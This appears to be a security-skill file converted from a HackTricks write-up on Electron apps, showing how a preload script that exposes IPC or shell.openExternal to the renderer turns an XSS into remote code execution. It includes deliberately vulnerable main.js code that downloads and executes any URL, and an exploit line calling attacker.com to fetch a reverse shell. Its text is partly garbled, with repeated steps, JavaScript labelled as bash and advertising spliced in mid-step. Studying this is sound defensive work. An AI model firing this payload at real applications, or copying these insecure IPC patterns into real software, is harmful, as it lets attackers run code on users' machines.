---
id: challenge-electron-contextisolation-rce-via-ipc-388b59
name: Electron contextIsolation RCE via IPC
description: Example from https://speakerdeck.com/masatokinugawa/how-i-hacked-microsoft-teams-and-got-150000-dollars-in-pwn2own?slide=21 (you have the full example of how MS Teams was abusing from XSS to RCE in those slides, this is just a very basic example):
category: web
triggers: [electron contextisolation rce via ipc, xss, unknown, electron, contextisolation, rce, ipc]
tools: [file]
artifacts: [.log]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-c5ca3a69b579
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Electron contextIsolation RCE via IPC

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-c5ca3a69b579.json` (`TECH-F35B971C61CB0870`)
**Source validation:** `imported`

## When to use

- Electron contextIsolation RCE via IPC
- xss
- Unknown

## Steps

### 1. Example 1

Check how the main.js listens on getUpdate and will download and execute any URL passed.\ Check also how preload.js exposes any IPC event from main. Exploit:

```bash
// Part of code of main.js
ipcMain.on('getUpdate', (event, url) => {
	console.log('getUpdate: ' + url)
	mainWindow.webContents.downloadURL(url)
	mainWindow.download_url = url
});
  
mainWindow.webContents.session.on('will-download', (event, item, webContents) => {
	console.log('downloads path=' + app.getPath('downloads'))
	console.log('mainWindow.download_url=' + mainWindow.download_url);
	url_parts = mainWindow.download_url.split('/')
	filename = url_parts[url_parts.length-1]
	mainWindow.downloadPath = app.getPath('downloads') + '/' + filename
	console.log('downloadPath=' + mainWindow.downloadPath)
	// Set the save path, making Electron not to prompt a save dialog.
	item.setSavePath(mainWindow.downloadPath)

	item.on('updated', (event, state) => {
		if (state === 'interrupted') {
			console.log('Download is interrupted but can be resumed')
		}
		else if (state === 'progressing') {
			if (item.isPaused()) console.log('Download is paused')
			else console.log(`Received bytes: ${item.getReceivedBytes()}`)
		}
	})

	item.once('done', (event, state) => {
		if (state === 'completed') {
			console.log('Download successful, running update')
			fs.chmodSync(mainWindow.downloadPath, 0755);
			var child = require('child_process').execFile;
			child(mainWindow.downloadPath, function(err, data) {
				if (err) { console.error(err); return; }
				console.log(data.toString());
			});
      			}
		else console.log(`Download failed: ${state}`)
	})
})
```

### 2. Example 1 (command 2)

Check how the main.js listens on getUpdate and will download and execute any URL passed.\ Check also how preload.js exposes any IPC event from main. Exploit:

```bash
// Part of code of preload.js
window.electronSend = (event, data) => {
	ipcRenderer.send(event, data);
};
```

### 3. Example 1 (command 3)

Check how the main.js listens on getUpdate and will download and execute any URL passed.\ Check also how preload.js exposes any IPC event from main. Exploit: Documented artifact: electronSend("getUpdate","https://attacker.com/path/to/revshell.sh");

### 4. Example 2

If the preload script exposes directly to the renderer a way to call shell.openExternal its possible to obtains RCE

```bash
// Part of preload.js code
window.electronOpenInBrowser = (url) => {
	shell.openExternal(url);
};
```

### 5. Example 3

Is the preload script exposes ways to completely communicate with the main process, an XSS will be able to send any event. The impact of this depends on what the main process exposes in terms of IPC. Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family,

```bash
window.electronListen = (event, cb) => {
	ipcRenderer.on(event, cb);
};

window.electronSend = (event, data) => {
	ipcRenderer.send(event, data);
};
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
